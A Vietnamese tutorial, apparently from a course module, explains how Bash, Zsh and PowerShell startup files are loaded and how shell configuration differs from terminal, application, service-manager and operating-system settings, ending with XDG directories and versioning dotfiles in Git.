# Quản lý dotfiles và phân biệt cấu hình shell với cấu hình hệ điều hành

## 1. Vấn đề thực tế: vì sao terminal đúng mà CI lại sai?

Bạn thêm `export PATH="$HOME/.local/bin:$PATH"` vào `~/.bashrc` và thấy lệnh `my-tool` chạy được trong terminal. Tuy nhiên, khi chạy trong CI, dịch vụ hệ thống hoặc một shell không tương tác, `my-tool` lại “command not found”. Ngược lại, sửa cấu hình theme của terminal làm màu chữ đổi, nhưng không khiến biến `PATH` bên trong một dịch vụ đang chạy tự cập nhật.

Nguyên nhân không nhất thiết là script sai. Thường là bạn đã **đặt cấu hình vào sai tầng hoặc sai thời điểm khởi động**. Một phiên shell, terminal emulator, hệ điều hành và một tiến trình nền có các cơ chế nạp cấu hình khác nhau.

Bài thuộc chương **Cấu hình khởi động** của module **OPERATING_SYSTEM_SHELL_AND_ENVIRONMENT**. Mục tiêu của module là làm chủ shell, đường dẫn, quoting, biến môi trường, luồng vào/ra, pipeline và mã thoát; thực hành script, điều khiển tiến trình, cấu hình `PATH` và đối chiếu Bash với PowerShell để tự động hóa an toàn, dễ kiểm tra.

Bài tập trung vào hai câu hỏi:

1. **Dotfile nào được đọc, trong hoàn cảnh nào, bởi chương trình nào?**
2. **Thiết lập đó chỉ tác động đến shell hay thực sự thuộc cấu hình hệ điều hành, terminal, ứng dụng hoặc dịch vụ?**

Sau bài học, bạn có thể nhận diện đúng startup file của Bash và PowerShell, tổ chức dotfiles có quản lý phiên bản, bảo vệ secret, viết cấu hình có điều kiện và kiểm tra được việc một tiến trình có nhận giá trị cấu hình hay không.

## 2. “Dotfile” không có nghĩa là “cấu hình của hệ điều hành”

Trên Unix và macOS, tên bắt đầu bằng dấu chấm thường được công cụ quản lý file coi là **ẩn khỏi danh sách mặc định**. Nhiều chương trình dùng các file này để lưu thiết lập ở mức người dùng:

- `~/.bashrc`: nội dung thường được Bash tương tác, không phải login shell, thực thi khi khởi động.
- `~/.bash_profile`: file mà Bash login shell có thể đọc.
- `~/.zshrc`: cấu hình tương tác của Zsh.
- `~/.config/...`: vị trí theo quy ước XDG của nhiều ứng dụng.
- `~/.gitconfig`: cấu hình người dùng của Git.
- `~/.ssh/config`: cấu hình phía client của SSH.

Nhưng **file bắt đầu bằng dấu chấm không tự có quyền điều chỉnh cả máy**. `~/.bashrc` thường chỉ ảnh hưởng những tiến trình Bash đọc nó, cùng một số child process được khởi tạo sau đó và kế thừa biến đã export.

Ngược lại, một file như `/etc/environment` hoặc một systemd unit có thể tham gia cấu hình phiên/dịch vụ ở tầng hệ thống, nhưng không nhất thiết được đọc bởi tất cả shell và tiến trình.

**Quy tắc:** phân loại cấu hình theo **chương trình tiêu thụ**, **phạm vi ảnh hưởng**, **thời điểm nạp** và **quyền sửa**, không dựa vào việc tên file có dấu chấm hay không.

## 3. Sơ đồ các tầng: terminal, shell, ứng dụng, hệ điều hành

```mermaid
flowchart TD
    U["User đăng nhập / tạo session"] --> OS["OS session hoặc process launcher"]
    OS --> T["Terminal emulator / SSH / CI runner"]
    OS --> S["Service manager / scheduler"]
    T --> SH["Bash, Zsh hoặc PowerShell"]
    SH --> APP["CLI và child process"]
    S --> SRV["Process dịch vụ"]
    D1["Shell startup files / profile"] -. "Được shell đọc theo điều kiện" .-> SH
    D2["Terminal settings"] -. "Được terminal đọc" .-> T
    D3["App dotfiles / XDG config"] -. "Được app đọc" .-> APP
    D4["Service unit / OS policy / environment"] -. "Được launcher áp dụng" .-> OS
    D5["Service configuration"] -. "Được dịch vụ đọc" .-> SRV
```

Các mũi tên chấm mô tả **quan hệ cấu hình**, không khẳng định thứ tự khởi động cố định trên mọi OS. Ví dụ terminal có thể được khởi chạy từ phiên đồ họa, còn CI runner thường không có terminal tương tác nào.

| Tầng | Ví dụ | Tác động chính | Không nên mặc định |
|---|---|---|---|
| Terminal emulator | Theme, font, phím tắt, cửa sổ | Giao diện và thiết bị terminal | Tự đổi biến của service |
| Shell startup | `~/.bashrc`, PowerShell profile | Alias, function, prompt, biến shell | Được mọi process đọc |
| Application config | `~/.gitconfig`, `~/.config/tool/config` | Hành vi ứng dụng cụ thể | Thay thiết lập OS toàn cục |
| Login/session environment | PAM/login manager, OS user environment | Giá trị truyền vào process được khởi tạo | Tự cập nhật process đã chạy |
| Service manager | systemd unit, Task Scheduler | Cách chạy, env, account, restart của service | Phải nạp shell profile |
| OS policy/system config | ACL, registry/system settings, system-wide rules | Hành vi máy hoặc user theo cơ chế OS | Có thể sửa an toàn bằng user dotfile |

## 4. Biến môi trường là ảnh chụp được truyền cho process con

Khi một process mới được tạo, nó thường nhận một **tập biến môi trường từ bên khởi tạo**, với những thay đổi theo API và cấu hình cụ thể. Sau đó, việc sửa `PATH` trong một shell không tự thay đổi environment của process khác đang chạy hoặc của process cha.

```bash
# Chạy trong subshell để không thay biến của phiên làm việc:
(
  unset MY_EXAMPLE_VAR
  MY_EXAMPLE_VAR='chỉ là biến shell'

  # Child không nhận biến chưa export:
  bash -c 'printf "Child sees <%s>\n" "${MY_EXAMPLE_VAR-}"'

  export MY_EXAMPLE_VAR
  bash -c 'printf "Child after export <%s>\n" "$MY_EXAMPLE_VAR"'
)
```

Ở ví dụ trên, `export` làm biến trở thành một phần environment mà Bash chuẩn bị cho các child process **sau đó**. Nó không “ghi biến vĩnh viễn vào OS”, không sửa process đã chạy và không thay đổi config của terminal emulator.

Một thay đổi trong `~/.bashrc` chỉ có hiệu lực với những phiên Bash **thực sự đọc file đó** (hoặc được source nó có chủ đích) và các tiến trình được khởi tạo sau khi nó thực thi. Việc mở tab mới hay đăng nhập lại có ảnh hưởng khác nhau tùy shell invocation.

## 5. Phạm vi cấu hình: process, user, host và dịch vụ

Hãy đặt câu hỏi *ai cần sử dụng giá trị này?*

| Nhu cầu | Phạm vi hợp lý | Ví dụ cách triển khai |
|---|---|---|
| Alias và prompt riêng khi gõ lệnh | Interactive shell | `~/.bashrc`, PowerShell profile |
| Hàm dùng trong script | Script/module có khai báo dependency | Nạp thư viện tường minh |
| `PATH` cho terminal Bash | Các Bash shell phù hợp | Startup file theo ngữ cảnh |
| `PATH` cho một CI job | CI step hoặc runner config | Environment của job |
| API key của một dịch vụ | Secret store/credential mechanism | Inject vào service qua kênh bảo mật |
| Biến của systemd service | Unit/drop-in/EnvironmentFile phù hợp | Service manager, không dựa `~/.bashrc` |
| Màu/font của terminal | Terminal settings | Cấu hình terminal emulator |
| File association, quyền hoặc policy hệ thống | Cơ chế OS | Admin/policy management |

**Đừng nâng cấu hình cá nhân thành system-wide chỉ để “cho lệnh chạy được”.** Việc thay `PATH` toàn hệ thống hoặc sửa file trong `/etc`/registry có thể ảnh hưởng nhiều chương trình ngoài ý định. Ưu tiên phạm vi hẹp nhất đáp ứng yêu cầu.

## 6. Trước khi sửa, xác định shell đang chạy và chế độ hoạt động

Một phiên terminal có thể được cấu hình dùng Bash, Zsh, PowerShell, fish hoặc shell khác. `$SHELL` trên Unix thường biểu thị login shell được cấu hình cho user, **không chắc là chương trình shell hiện tại**.

Trong Bash:

```bash
printf 'Bash version: %s\n' "$BASH_VERSION"
printf 'Shell flags: <%s>\n' "$-"

case $- in
  *i*) printf 'Đây là phiên Bash tương tác\n' ;;
  *)   printf 'Đây là phiên Bash không tương tác\n' ;;
esac

if shopt -q login_shell; then
  printf 'Đây là Bash login shell\n'
else
  printf 'Đây là Bash không phải login shell\n'
fi
```

Cờ `i` trong `$-` cho biết Bash đang tương tác; `shopt -q login_shell` giúp nhận diện Bash login shell. Hai trục **interactive** và **login** độc lập. Một shell có thể tương tác nhưng không login, login nhưng không tương tác, hoặc cả hai.

Trong PowerShell:

```powershell
$PSVersionTable.PSVersion
$PSVersionTable.PSEdition
$Host.Name
```

Đó là thông tin runtime/host, không tự cho biết mọi profile sẽ được nạp. Có thể khởi chạy PowerShell với `-NoProfile` hoặc trong host riêng.

## 7. Ma trận Bash: login và interactive là hai trục khác nhau

| Bash invocation điển hình | Interactive? | Login? | Cấu hình đọc theo quy tắc chính |
|---|---|---|---|
| `bash` khi có terminal tương tác | Có | Không | `~/.bashrc` |
| `bash -i` | Có | Không | `~/.bashrc` |
| `bash -l` trong terminal | Có | Có | `/etc/profile` và user login file đầu tiên phù hợp |
| `bash -lc 'command'` | Không | Có | Các login startup files |
| `bash -c 'command'` | Không | Không | Không tự đọc `~/.bashrc`; có thể đọc `BASH_ENV` nếu được đặt |
| `bash --noprofile` trong ngữ cảnh login | Tùy | Có thể | Bỏ login startup files |
| `bash --norc -i` | Có | Không | Bỏ `~/.bashrc` |

Bash login shell thường đọc `/etc/profile` (nếu tồn tại), rồi thử **file đầu tiên có thể đọc** theo thứ tự:

1. `~/.bash_profile`
2. `~/.bash_login`
3. `~/.profile`

**Không tự động đọc cả ba.** Nếu `~/.bash_profile` tồn tại và được đọc, `~/.profile` không được Bash đọc tiếp theo quy tắc lựa chọn này. Vì vậy tạo một `.bash_profile` mới có thể vô tình bỏ mất thiết lập từng được đặt trong `.profile`.

Các bản phân phối có thể thêm convention riêng như `/etc/bash.bashrc` hoặc `/etc/profile.d/*.sh`; chúng không được bảo đảm là đường đọc trực tiếp của Bash theo cùng một cách trên mọi OS.

## 8. Bash: `~/.bashrc` dành cho tương tác, không phải tất cả script

`~/.bashrc` thường là nơi đặt:

- Alias gõ tắt khi dùng terminal.
- Prompt `PS1` và command completion.
- Key bindings, thiết lập history dành cho shell tương tác.
- Các hàm tiện ích người dùng.
- Tùy chọn interactive như màu `ls` khi đã kiểm tra capability.

Ví dụ có kiểm tra tương tác:

```bash
# Ví dụ nội dung ~/.bashrc, không chạy ghi file.
case $- in
  *i*) ;;
  *) return ;;
esac

# Chỉ đặt những thứ phục vụ phiên interactive ở bên dưới.
alias ll='ls -l'
```

`return` trong ví dụ hợp lệ khi file được `source` hoặc Bash đang đọc startup file; **đừng dán riêng `return` vào script executable ở top level** rồi coi đó là exit code. Ở một `~/.bashrc` thật, dùng guard rõ để những lệnh như `stty`, `tput` hoặc prompt không phá phiên non-interactive có thể nạp file bằng cơ chế khác.

Nếu script cần alias hoặc hàm từ `~/.bashrc` mới chạy được, đó thường là một **dependency ẩn**. Tốt hơn là nạp thư viện script tường minh hoặc gọi executable bằng argv rõ ràng.

## 9. Bash: `~/.bash_profile` và `~/.profile` dùng cho login context

Một login startup file thường dùng để thiết lập environment theo phiên đăng nhập và nạp cấu hình interactive nếu thích hợp.

```bash
# Ví dụ ~/.bash_profile:
# Chỉ nạp .bashrc khi shell tương tác và file có thể đọc.
if [[ $- == *i* && -r $HOME/.bashrc ]]; then
  . "$HOME/.bashrc"
fi

# Cấu hình environment thật sự cần cho login session có thể đặt riêng.
```

Trong cấu hình nhiều hệ, `~/.bash_profile` cũng có thể nạp `~/.profile` nếu người dùng thiết kế như vậy; đây là hành động **explicit**, không phải hành vi mặc định của Bash khi nó thấy cả hai file.

`~/.profile` là quy ước của nhiều POSIX login shells và login/session managers. Không đặt cú pháp riêng Bash như array hoặc `[[ ]]` vào `~/.profile` nếu file còn được `/bin/sh` hoặc shell khác đọc.

## 10. Bash non-interactive và biến `BASH_ENV`

Khi Bash chạy **không tương tác và không login** theo chế độ Bash thông thường, nó có thể dùng nội dung biến `BASH_ENV` làm đường dẫn tới file được đọc trước khi thực thi script:

```bash
# Mô hình ví dụ, không dùng để thay cấu hình máy:
# BASH_ENV=/absolute/path/to/ci-env.bash bash -c 'printf "%s\n" "$VAR"'
```

Đặc điểm quan trọng:

- `BASH_ENV` phải được truyền qua environment nếu muốn child Bash nhận nó.
- Bash mở file được chỉ định; nó **không tự tìm trong `PATH`** theo tên.
- `BASH_ENV` không phải bảo đảm tương thích với POSIX `sh`, Zsh hoặc PowerShell.
- Nó có thể là **dependency ẩn nguy hiểm** nếu file được đọc từ đường dẫn không tin cậy.
- Một login invocation, shell tên `sh` hoặc môi trường đặc quyền có thể áp dụng quy tắc khác.

Ngoài quy tắc thông thường, Bash còn có xử lý đặc thù khi nhận diện lệnh không tương tác chạy qua remote shell daemon (như một số cách gọi SSH); trong một số trường hợp Bash có thể đọc `~/.bashrc`. Vì vậy **không suy rằng noninteractive tuyệt đối không bao giờ nạp bashrc**. Hãy kiểm tra đúng invocation và guard tương tác trước code UI có side effect.

Với script CI quan trọng, **nên khởi tạo dependency tường minh** thay vì phụ thuộc profile người dùng hoặc một `BASH_ENV` không được kiểm soát.

## 11. Bash: vì sao `bash -lc` và `bash -c` có thể khác nhau?

Cùng một câu lệnh:

```bash
bash -c 'printf "PATH=%s\n" "$PATH"'
bash -lc 'printf "PATH=%s\n" "$PATH"'
```

Lệnh đầu khởi chạy Bash non-interactive, non-login; lệnh thứ hai yêu cầu login behavior. Hai process có thể có `PATH` khác nhau nếu login profile chỉnh environment.

Điều này không có nghĩa giải pháp cho mọi lỗi script là thay `bash -c` bằng `bash -lc`. Cách ấy làm script phụ thuộc code trong profile, có thể in output ngoài ý muốn, thay `PATH`, shell options và tăng bề mặt lỗi/bảo mật.

**Giải pháp vững hơn:** ghi rõ những biến/lệnh mà job cần ngay trong launcher, CI config hoặc script, đồng thời dùng startup files cho những thiết lập thuộc phiên người dùng.

## 12. Bash logout file và việc không nên dùng nó làm cơ chế cleanup chung

Bash login shell có thể đọc `~/.bash_logout` khi một **interactive login shell** kết thúc theo những điều kiện phù hợp. Đây không phải cleanup hook bảo đảm chạy sau mọi script, crash hoặc SIGKILL.

- Script non-interactive không tự dùng `~/.bash_logout` làm cleanup.
- Terminal đóng đột ngột không đảm bảo mọi file trong home được xử lý.
- Không dọn dữ liệu system-wide, xóa token hoặc kill process hàng loạt trong logout file.
- Cleanup tài nguyên của một script nên nằm trong **chính script**, ví dụ `trap ... EXIT` khi phù hợp.

Dùng logout file cho những tác vụ user-session nhẹ, có hiệu lực rõ; không thay thế scheduler/supervisor hay crash recovery.

## 13. Zsh: các startup file có thứ tự khác Bash

Nhiều máy macOS hiện đại dùng **Zsh** làm login shell mặc định. Không chuyển nguyên file Bash sang Zsh rồi giả định cùng thứ tự đọc.

Một cách nhìn ngắn gọn về các file Zsh thông dụng:

| File | Ngữ cảnh Zsh thường đọc | Nội dung phù hợp |
|---|---|---|
| `~/.zshenv` | Gần như mọi lần khởi chạy Zsh | Cấu hình cực nhỏ, tránh output và lệnh đắt |
| `~/.zprofile` | Login shell | Environment cần cho login |
| `~/.zshrc` | Interactive shell | Prompt, alias, completion |
| `~/.zlogin` | Login shell, sau giai đoạn cấu hình tương tác | Logic đặc thù login, có cân nhắc side effects |
| `~/.zlogout` | Khi login shell thoát theo quy tắc Zsh | Việc logout rất giới hạn |

Zsh còn có file hệ thống tương ứng như `/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc` theo OS/config; vị trí thực tế có thể tùy cách build và biến `ZDOTDIR`.

**Đặc biệt thận trọng với `.zshenv`:** vì được đọc cả khi shell không tương tác, đặt banner, `stty`, lệnh mạng hoặc plugin nặng ở đây có thể làm mọi `zsh -c` chậm, gây hỏng script hoặc tạo output ngoài dự kiến.

Ví dụ logic nên dành cho `~/.zshrc`:

```zsh
# Mẫu minh họa trong file .zshrc:
alias ll='ls -l'
# Thiết lập prompt/completion chỉ phục vụ interactive shell.
```

`.bashrc` và `.zshrc` không là cùng file. Nếu cả hai shell cùng cần một biến chung, nên tổ chức **dữ liệu/logic portable tách biệt**, sau đó nạp vào đúng startup file; không source code Bash-only từ Zsh.

## 14. Không biến `~/.profile` thành file chung cho mọi shell

`~/.profile` có ý nghĩa trong nhiều shell/login mechanisms, nhưng không phải “tập cấu hình chung luôn được mọi shell đọc”. Ví dụ:

- Bash login shell có thể đọc `~/.profile` **chỉ khi** không có user login file ưu tiên cao hơn, trừ khi được source thủ công.
- Zsh thường dùng `~/.zprofile`, không mặc định coi `~/.profile` là startup file chính của nó.
- Fish có syntax khác Bash/POSIX shell; không thể source một file nhiều lệnh `export` và trông đợi nó hiểu giống Bash.
- GUI login sessions và process services có thể hoàn toàn không đọc `~/.profile`.

Nếu cần chia sẻ vài giá trị đơn giản giữa các môi trường, có thể dùng một file **dữ liệu cấu hình không thực thi** rồi có loader riêng cho từng runtime. Điều này an toàn hơn việc source một file shell chứa code mà mọi chương trình được yêu cầu hiểu giống nhau.

**Không coi `source` là parser của file `KEY=VALUE` bất kỳ.** Source là **thực thi code**, nên file phải có quyền sở hữu/độ tin cậy tương đương script.

## 15. PowerShell: `$PROFILE` không chỉ là một file

PowerShell có hệ thống **profile scripts** để tùy chỉnh khi khởi động. Biến `$PROFILE` thường trỏ tới profile của *current user, current host*, nhưng còn các thuộc tính chỉ tới những phạm vi khác:

```powershell
$PROFILE
$PROFILE.CurrentUserCurrentHost
$PROFILE.CurrentUserAllHosts
$PROFILE.AllUsersCurrentHost
$PROFILE.AllUsersAllHosts
```

Các profile thường được áp dụng theo thứ tự mức độ từ rộng đến cụ thể:

1. **AllUsersAllHosts**
2. **AllUsersCurrentHost**
3. **CurrentUserAllHosts**
4. **CurrentUserCurrentHost**

File cụ thể có thể **không tồn tại**; `$PROFILE` cung cấp đường dẫn dự kiến chứ không chứng minh đã được nạp. Điều kiện đọc phụ thuộc invocation, host, tùy chọn khởi động và chính sách thực thi trên nền tảng.

| Phạm vi | Ý định | Cẩn trọng |
|---|---|---|
| AllUsersAllHosts | Thiết lập chung cho mọi user/host phù hợp | Quyền quản trị và tác động rộng |
| AllUsersCurrentHost | Thiết lập chung cho một PowerShell host | Host name/path có thể khác |
| CurrentUserAllHosts | Cấu hình user áp dụng cho nhiều host | Tránh output/side effects không phù hợp |
| CurrentUserCurrentHost | Tùy chỉnh host đang sử dụng | Thích hợp prompt, key binding, theme |

**Không sửa một profile AllUsers chỉ để thay prompt của một người.** Phân quyền và phạm vi là một phần của thiết kế.

## 16. PowerShell: profile paths khác giữa Windows PowerShell 5.1 và PowerShell 7+

Đường dẫn profile có thể khác theo phiên bản, OS, user home và host. Ví dụ **thường gặp** trên Windows:

```text
Windows PowerShell 5.1:
  Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1

PowerShell 7+:
  Documents\PowerShell\Microsoft.PowerShell_profile.ps1

Một PowerShell host khác, chẳng hạn editor, có thể dùng tên file
CurrentUserCurrentHost riêng.
```

Không hardcode đường dẫn này khi viết installer hoặc script quản lý dotfiles. **Hãy hỏi chính instance PowerShell đích bằng `$PROFILE`** và các thuộc tính, vì Documents folder có thể được chuyển hướng và PowerShell trên macOS/Linux dùng quy ước khác.

Chỉ kiểm tra, không ghi gì:

```powershell
$profiles = [ordered]@{
    CurrentUserCurrentHost = $PROFILE.CurrentUserCurrentHost
    CurrentUserAllHosts    = $PROFILE.CurrentUserAllHosts
    AllUsersCurrentHost    = $PROFILE.AllUsersCurrentHost
    AllUsersAllHosts       = $PROFILE.AllUsersAllHosts
}

foreach ($name in $profiles.Keys) {
    $path = $profiles[$name]
    [pscustomobject]@{
        Scope  = $name
        Path   = $path
        Exists = Test-Path -LiteralPath $path
    }
}
```

Đây là **kiểm kê**, không phải lời mời tạo cả bốn file. Chỉ tạo và bảo trì profile thật sự cần cho mục đích đã xác định.

## 17. PowerShell: `-NoProfile` và profile side effects

PowerShell có thể được gọi với tùy chọn `-NoProfile` để bỏ qua việc nạp các profile scripts:

```powershell
# Mẫu minh họa cho PowerShell 7+ nếu đã cài executable pwsh:
# pwsh -NoProfile -NonInteractive -Command 'Get-Date'

# Mẫu tương ứng trên Windows PowerShell 5.1:
# powershell.exe -NoProfile -NonInteractive -Command 'Get-Date'
```

Trong CI và script tự động, `-NoProfile` thường giúp giảm dependency vào dotfiles của tài khoản chạy. Tuy nhiên:

- Nó **không xóa environment đã được parent process truyền vào**.
- Nó không tự vô hiệu tất cả module/config của mọi ứng dụng được gọi.
- Nó không làm thay quyền OS hoặc thay đổi execution policy thực tế.
- Một script vẫn có thể tự `. ./something.ps1` hoặc `Import-Module` theo code của nó.

**Không dùng profile để silently import những module mà script sản xuất bắt buộc cần**. Hãy khai báo module, version và logic import trong chính script hoặc deployment configuration.

## 18. PowerShell: phân biệt biến session và environment

`$x` là một biến PowerShell. `$env:NAME` truy cập biến môi trường của process PowerShell hiện tại:

```powershell
$sessionOnly = 'temporary'
$env:MY_DEMO_ENV = 'passed-to-child'

Write-Output "Session variable: $sessionOnly"
Write-Output "Environment variable: $env:MY_DEMO_ENV"

Remove-Item Env:MY_DEMO_ENV
Remove-Variable sessionOnly
```

Việc sửa `$env:MY_DEMO_ENV` không tự lưu giá trị vào registry/user environment của Windows hay profile PowerShell. Các process đã chạy **không nhận giá trị mới** chỉ vì session hiện tại vừa thay nó.

Trên Windows, user/machine environment variables có thể được quản lý bằng API hoặc cấu hình hệ điều hành. Ví dụ API:

```powershell
# CHỈ MINH HỌA, không chạy để thay OS settings:
# [Environment]::SetEnvironmentVariable('MY_TOOL_HOME', 'C:\Tools', 'User')
```

Đây là thao tác ở tầng **persistent user environment trên Windows**, không tương đương gán `$env:...` của process hiện tại; process đang chạy có thể vẫn giữ snapshot cũ.

## 19. Terminal theme và PowerShell profile điều chỉnh hai thứ khác nhau

Ví dụ bạn muốn:

- **Font, kích thước, theme, phím tắt và tab title:** do terminal emulator/host quản lý.
- **Prompt, alias, function và completion của PowerShell:** do profile PowerShell hoặc module tương ứng.
- **Biến môi trường của một PowerShell process:** được truyền từ process cha hoặc được đặt trong session/startup.
- **Cấu hình đăng nhập Windows và quyền truy cập:** do OS/policy.

Một terminal emulator có thể sử dụng JSON/settings UI riêng. PowerShell profile là script `.ps1`; **đừng chép JSON settings terminal vào profile PowerShell**, hoặc chép cú pháp PowerShell vào `settings.json` rồi trông đợi terminal thực thi nó.

Tương tự, màu ANSI/`$PSStyle` trong PowerShell không tự thay theme font của toàn bộ terminal. Terminal còn có thể mở Bash, cmd.exe và các chương trình khác trong cùng giao diện.

## 20. Linux: `/etc/profile`, `/etc/environment` và application config khác nhau

Các tên thường gặp nhưng **không có một quy tắc chung bắt buộc mọi bản phân phối phải áp dụng giống nhau**:

| Vị trí | Thường thuộc tầng | Lưu ý quan trọng |
|---|---|---|
| `/etc/profile` | Startup cho nhiều login shell kiểu Bourne | Shell nào nạp phụ thuộc invocation |
| `/etc/profile.d/` | Convention scripts do `/etc/profile` có thể nạp | Không phải directory được kernel tự thực thi |
| `/etc/bash.bashrc` | System-wide Bash interactive config trên một số distro | Không phải Bash startup file universal |
| `/etc/environment` | Environment được một số login/PAM mechanisms nạp | **Không phải shell script chuẩn** để `source` tùy ý |
| `/etc/systemd/system/*.service` | Systemd service unit/config | Service manager quyết định environment |
| `/etc/ssh/sshd_config` | Cấu hình SSH server | Không là dotfile và không sửa PATH của mọi app |
| `~/.ssh/config` | SSH client theo user | Không là server config |
| `~/.config/app/...` | Cấu hình ứng dụng user | Chỉ ứng dụng tương ứng đọc |

**Đặc biệt:** nhiều hệ thống xem `/etc/environment` là file gán biến đơn giản, không xử lý đầy đủ shell expansion, `export`, functions hay pipelines. Viết `PATH="$HOME/bin:$PATH"` vào đây **không có cùng ngữ nghĩa** như đặt trong `~/.bashrc`.

Không khuyên người học sửa file `/etc/*` khi chưa có yêu cầu admin cụ thể, bản sao lưu và hiểu cơ chế reload. Trong tài liệu này, tất cả thao tác trên OS config chỉ là ví dụ phân loại.

## 21. Systemd service không tự source `~/.bashrc`

Một service do systemd khởi tạo thường không đi qua Bash interactive startup. Nếu service cần `PATH`, API key reference hoặc working directory, chúng phải được cấu hình **trong service manager/app deployment**, không trông đợi người quản trị đã mở terminal và đặt `export`.

Ví dụ **minh họa cấu hình service**, không áp dụng lên máy:

```ini
[Service]
User=appuser
WorkingDirectory=/srv/my-app
Environment="APP_MODE=production"
ExecStart=/usr/local/bin/my-app
```

Những giá trị như `Environment=` thuộc configuration grammar của systemd unit, **không phải cú pháp file `~/.bashrc`**. Một số phiên bản/thiết lập cho phép `EnvironmentFile=` để nạp file biến, nhưng format/phép expand phải tuân theo systemd, không tự là shell script.

Muốn một cấu hình service thay đổi hiệu lực, thường phải cập nhật unit/drop-in theo quyền và khởi động lại/reload bằng quy trình vận hành thích hợp. Một process đang chạy không tự nhận mọi giá trị mới.

Đối với service chạy bằng user manager, cron, container hoặc Kubernetes, quy tắc launcher khác nhau; không tổng quát hóa systemd cho mọi môi trường Linux.

## 22. macOS: Zsh và launchd/GUI environment là hai tầng

Trên macOS, terminal có thể mở Zsh login shell, nhưng ứng dụng GUI và tác vụ do **launchd** khởi tạo không nhất thiết lấy environment bằng cách source `~/.zprofile` hoặc `~/.zshrc`.

Các trường hợp cần tách:

- **Terminal Zsh:** startup files theo cách Zsh được gọi.
- **GUI app mở từ Dock/Finder:** environment phụ thuộc launch services/launchd và app launcher.
- **LaunchAgent/LaunchDaemon:** có cấu hình theo cơ chế launchd, không mặc định đọc dotfiles của user.
- **Tool chạy từ IDE:** IDE có thể tự tạo process environment khác tab terminal.
- **SSH session:** login/nonlogin/PTY phụ thuộc phương thức kết nối.

Vì vậy một `PATH` đặt trong `.zshrc` có thể hoạt động với terminal nhưng không tồn tại trong service hoặc GUI app. Cần sửa **đúng launcher** hoặc khai báo đường dẫn executable tường minh, không cố source profile tương tác trong mọi process.

## 23. Windows: Process/User/Machine environment là ba phạm vi khác nhau

Trên Windows, environment variables thường được phân loại theo:

- **Process:** snapshot hiện tại; có thể thay bằng `$env:...` trong PowerShell.
- **User:** cấu hình environment bền vững của tài khoản, áp dụng cho các process mới qua cơ chế OS/session.
- **Machine:** cấu hình environment ở mức máy, có tác động rộng và thường cần quyền quản trị.

Khi User/Machine environment thay đổi, **process đã chạy không được cập nhật tự động một cách đáng tin cậy**. Ngay cả một terminal mới mở từ process cha cũ có thể tiếp tục thừa hưởng environment cũ cho tới khi launcher/session cập nhật.

Với PATH trên Windows, cần hiểu:

- Dấu phân cách PATH là `;`, không phải `:` như Unix.
- Đường dẫn có khoảng trắng phải được truyền đúng cách cho chương trình nhận.
- Không chép Bash `export PATH=...` vào profile PowerShell.
- Không thay Machine PATH chỉ vì một tool user cần dùng.
- Trong script/CI, dùng đường dẫn executable được xác định hoặc môi trường của job.

**Không dùng lời khuyên “chạy PowerShell với quyền Administrator” như cách chữa lỗi cấu hình chung.** Quyền cao mở rộng phạm vi rủi ro và không giải quyết sai tầng cấu hình.

## 24. XDG Base Directory: quy ước quản lý dotfiles cho ứng dụng

Trên nhiều hệ Unix, XDG Base Directory Specification cung cấp các vị trí thường dùng:

| Biến | Mặc định thường được ứng dụng suy ra khi không đặt | Loại dữ liệu |
|---|---|---|
| `XDG_CONFIG_HOME` | `$HOME/.config` | Cấu hình người dùng |
| `XDG_DATA_HOME` | `$HOME/.local/share` | Dữ liệu ứng dụng |
| `XDG_CACHE_HOME` | `$HOME/.cache` | Cache có thể tái tạo |
| `XDG_STATE_HOME` | `$HOME/.local/state` | Trạng thái theo user |
| `XDG_RUNTIME_DIR` | Do login/session manager cung cấp, không có fallback tương đương chung | Socket, PID/lock/runtime objects |

Không phải mọi ứng dụng tôn trọng các biến này. Một chương trình cũ có thể vẫn đọc `~/.toolrc`; một chương trình mới có thể đọc `~/.config/tool/config.toml` hoặc một đường dẫn do flag chỉ định.

`XDG_RUNTIME_DIR` khác thư mục cấu hình: nó có ràng buộc quyền, tính riêng tư và vòng đời phiên, **không nên tùy ý đặt nó bằng `/tmp` hay commit vào dotfiles**.

Các đường dẫn trong biến XDG Base Directory nhìn chung cần là **đường dẫn tuyệt đối** theo quy ước; giá trị tương đối có thể bị ứng dụng bỏ qua. Không coi các biến XDG là cơ chế vượt quyền sở hữu hoặc sandbox của ứng dụng.

Tổ chức directory theo XDG giúp home bớt lộn xộn, nhưng **không được tự di chuyển file của ứng dụng nếu app chưa hỗ trợ đường dẫn mới**.

## 25. Cấu hình ứng dụng: thứ tự ưu tiên không thuộc quyền shell quyết định

Ngay cả khi cả shell lẫn ứng dụng đều có dotfiles, **ứng dụng** quyết định file nào được đọc và tham số nào ghi đè tham số nào.

Ví dụ với một CLI giả định, thứ tự có thể là:

```text
Giá trị mặc định trong chương trình
      ↓
Cấu hình system
      ↓
Cấu hình user theo XDG hoặc dotfile truyền thống
      ↓
Cấu hình project / working directory
      ↓
Biến môi trường
      ↓
CLI flags
```

Đây chỉ là **một ví dụ về precedence**, không phải thứ tự chung của tất cả phần mềm. Một số tool ưu tiên environment hơn flag, có tool ghép các danh sách, có tool từ chối đọc project config không tin cậy, hoặc có các quy tắc đặc thù.

Để tìm cấu hình hiệu lực của một chương trình:

1. Xác định **executable và phiên bản** đang chạy.
2. Tra tài liệu hoặc lệnh introspection của chính chương trình.
3. Kiểm tra flag chỉ định config path, environment override và working directory.
4. Xem application có đọc system/user/project config không và theo thứ tự nào.
5. Kiểm tra **process thực** đang được launcher nào khởi chạy.

Không kết luận “đã sửa `~/.config/tool/config` nên chắc chắn có hiệu lực” chỉ từ việc file tồn tại.

## 26. Dotfiles dưới Git: mục đích là versioning, không phải đồng bộ mọi tệp trong home

Một repository dotfiles có thể quản lý **những cấu hình cá nhân có chủ đích**, không phải sao chép toàn bộ `$HOME`:

```text
dotfiles/
  README.md
  shell/
    bashrc
    bash_profile
    common-env.sh
  powershell/
    profile.ps1
  git/
    gitconfig
  terminal/
    theme.example.json
  templates/
    local.env.example
  scripts/
    check-config.sh
```

Mỗi file trong repository phải có **mục đích, môi trường áp dụng và cơ chế cài đặt**. Những giá trị host-specific, token/secret, cache, history, private key hoặc output runtime không nên được đưa vào repository mặc định.

Ưu điểm của Git:

- Xem thay đổi qua diff.
- Có lịch sử và commit message.
- Review trước khi đồng bộ nhiều máy.
- Có thể rollback các cấu hình được quản lý.
- Có thể kiểm tra syntax, schema và policy trong CI.

